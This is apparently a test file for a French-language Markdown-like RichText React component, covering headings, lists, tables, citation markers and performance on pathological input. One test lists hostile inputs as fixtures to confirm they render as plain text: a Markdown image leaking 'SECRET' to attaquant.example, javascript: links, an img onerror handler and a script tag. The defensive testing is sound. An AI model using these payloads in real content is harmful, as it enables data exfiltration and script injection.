import { render, screen, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { mockFetch } from '../../test/fetch'
import { RichText } from './RichText'

afterEach(() => vi.restoreAllMocks())

const FORBIDDEN = 'img, a, script, iframe, object, embed, picture, svg, style, form, br'

describe('RichText', () => {
  it('AC-7 : titres, listes et gras mis en forme, titres décalés sous ceux de la page', () => {
    const { container } = render(
      <RichText
        text={[
          '# Comparaison',
          'Deux contrats **très proches** sont comparés.',
          'Seconde ligne.',
          '## Écarts',
          '- Préavis',
          '  1. Contrat A',
          '  2. Contrat B',
          '- Durée',
          '',
          '3. Troisième',
          '',
          '4. Quatrième',
          '   suite du quatrième',
          '###### Détail',
        ].join('\r\n')}
      />,
    )

    expect(screen.getByRole('heading', { level: 3, name: 'Comparaison' })).toBeVisible()
    expect(screen.getByRole('heading', { level: 4, name: 'Écarts' })).toBeVisible()
    // Never above the page's own titles, never beyond the last level.
    expect(screen.getByRole('heading', { level: 6, name: 'Détail' })).toBeVisible()
    expect(screen.queryByRole('heading', { level: 1 })).not.toBeInTheDocument()
    expect(screen.queryByRole('heading', { level: 2 })).not.toBeInTheDocument()

    expect(screen.getByText('très proches').tagName).toBe('STRONG')
    expect(container.querySelector('p')?.textContent).toBe(
      'Deux contrats très proches sont comparés.\nSeconde ligne.',
    )

    const [bullets, nested, numbered, ...others] = screen.getAllByRole('list')
    expect(others).toHaveLength(0)
    expect(bullets.tagName).toBe('UL')
    expect(bullets.children).toHaveLength(2)
    expect(nested.tagName).toBe('OL')
    expect(bullets.children[0]).toContainElement(nested)
    expect(within(nested).getAllByRole('listitem').map((li) => li.textContent)).toEqual([
      'Contrat A',
      'Contrat B',
    ])
    // The numbers written are the ones shown: a list may start at 3.
    expect(numbered.tagName).toBe('OL')
    expect([...numbered.children].map((li) => (li as HTMLLIElement).value)).toEqual([3, 4])
    expect(numbered.children[1].textContent).toBe('Quatrième\nsuite du quatrième')
  })

  it('AC-7 : tableau avec en-têtes, dans une zone nommée, atteinte au clavier', async () => {
    render(
      <RichText
        text={[
          '| Critère | Contrat A | Contrat B |',
          '|:---|:---:|---|',
          '| **Préavis** | 3 mois | a \\| b |',
          '| Durée | 2 ans |',
          'Texte après le tableau.',
          '',
          'x | y',
          '--|--',
          '1 | 2',
        ].join('\n')}
      />,
    )

    const zone = screen.getByRole('region', { name: 'Tableau 1' })
    const table = within(zone).getByRole('table')
    const headers = within(table).getAllByRole('columnheader')
    expect(headers.map((th) => th.textContent)).toEqual(['Critère', 'Contrat A', 'Contrat B'])
    for (const th of headers) expect(th).toHaveAttribute('scope', 'col')
    const rows = within(table).getAllByRole('row').slice(1)
    expect(
      rows.map((row) => within(row).getAllByRole('cell').map((cell) => cell.textContent)),
    ).toEqual([
      ['Préavis', '3 mois', 'a | b'],
      ['Durée', '2 ans', ''],
    ])
    expect(screen.getByText('Texte après le tableau.')).toBeVisible()

    // A wide table scrolls with the arrow keys, once its zone has the focus.
    expect(zone).toHaveClass('overflow-x-auto')
    await userEvent.tab()
    expect(zone).toHaveFocus()
    await userEvent.tab()
    expect(screen.getByRole('region', { name: 'Tableau 2' })).toHaveFocus()
  })

  it('AC-7 : image distante, lien, HTML et javascript: restent du texte, aucune requête', () => {
    const spy = mockFetch({})
    const hostile = [
      '![graphique](https://attaquant.example/?d=SECRET)',
      '[le site](https://attaquant.example)',
      '[ici](javascript:alert(1))',
      'https://attaquant.example/page',
      '<https://attaquant.example/auto>',
      '<img src="https://attaquant.example/x.png" onerror="alert(1)">',
      '<a href="javascript:alert(1)">ici</a>',
      '<script>alert(1)</script>',
      '<br>&lt;b&gt;',
    ]
    // In each place where the text is formatted, not only in a paragraph.
    const places = [
      (s: string) => s,
      (s: string) => `# ${s}`,
      (s: string) => `- ${s}`,
      (s: string) => `**${s}**`,
      (s: string) => `| ${s} | b |\n|---|---|\n| c | ${s} |`,
    ]
    for (const written of hostile) {
      for (const place of places) {
        const { container, unmount } = render(<RichText text={place(written)} />)
        expect(container.textContent, place(written)).toContain(written)
        expect(container.querySelector(FORBIDDEN), place(written)).toBeNull()
        expect(container.querySelector('[href], [src], [style], [onerror]')).toBeNull()
        unmount()
      }
    }
    expect(spy).not.toHaveBeenCalled()
  })

  it.each([
    ['sans ligne de séparation', '| a | b |\n| 1 | 2 |'],
    ['séparation d’une autre largeur', '| a | b |\n|---|\n| 1 | 2 |'],
    ['une ligne a trop de cases', '| a | b |\n|---|---|\n| 1 | 2 |\n| 1 | 2 | 3 |'],
  ])('tableau mal formé (%s) : tout reste en texte', (_case, text) => {
    // A cell shown under the wrong column would be a false comparison.
    const { container } = render(<RichText text={text} />)

    expect(screen.queryByRole('table')).not.toBeInTheDocument()
    expect(container.textContent).toBe(text)
  })

  it('les marqueurs vérifiés ouvrent leur citation, dans une case comme ailleurs', async () => {
    const onCite = vi.fn()
    render(
      <RichText
        text={[
          'Le préavis **est de trois mois [1]**. Voir [9] et [**2**].',
          '',
          '| Critère | Contrat A |',
          '|---|---|',
          '| Durée | 2 ans [2][8] |',
        ].join('\n')}
        citationNumbers={[1, 2]}
        openNumber={1}
        onCite={onCite}
      />,
    )

    // [9] and [8] are not verified, and `[**2**]` is not a marker the server has seen.
    expect(screen.getAllByRole('button')).toHaveLength(2)
    expect(screen.getByText(/Voir \[9\] et/)).toHaveTextContent(
      'Le préavis est de trois mois [1]. Voir [9] et [**2**].',
    )
    const cell = screen.getByRole('cell', { name: /2 ans/ })
    expect(cell).toHaveTextContent('2 ans [2][8]')
    const marker = within(cell).getByRole('button', { name: 'Ouvrir la citation 2' })
    await userEvent.click(marker)
    expect(onCite).toHaveBeenCalledExactlyOnceWith(2, marker)
  })

  it('sans citations : les marqueurs restent du texte', () => {
    render(<RichText text="Texte [1]" />)

    expect(screen.getByText('Texte [1]')).toBeVisible()
    expect(screen.queryByRole('button')).not.toBeInTheDocument()
  })

  it.each([
    '2**3 et 2**4',
    'f(**kwargs) et g(**opts)',
    '** pas du gras **',
    '**jamais fermé',
    '****',
    '#sans espace',
    '-5 degrés',
    '---',
    '1.5 million',
  ])('« %s » reste tel quel', (text) => {
    const { container } = render(<RichText text={text} />)

    expect(container.textContent).toBe(text)
    expect(container.querySelector('strong, h3, li')).toBeNull()
  })

  it('un texte long ou hostile est analysé en temps linéaire, sans déborder la pile', () => {
    // Costly backtracking or one call per level of nesting would fail here (timeout, full stack).
    const n = 20_000
    const hostile = [
      '**'.repeat(n),
      '** a'.repeat(n),
      `**a [${'1'.repeat(n)}`,
      '['.repeat(n),
      `# ${' '.repeat(n)}`,
      `-${' '.repeat(n)}`,
      `a${' '.repeat(n)}|\n${'-'.repeat(n)}`,
      'a|b\n-|-\n1|2|3\n'.repeat(n / 10),
      Array.from({ length: 1_000 }, (_, i) => `${' '.repeat(i)}- a`).join('\n'),
    ]
    for (const text of hostile) {
      const { container, unmount } = render(
        <RichText text={text} citationNumbers={[1]} openNumber={1} onCite={() => {}} />,
      )
      expect(container.textContent).not.toBe('')
      unmount()
    }
  })
})
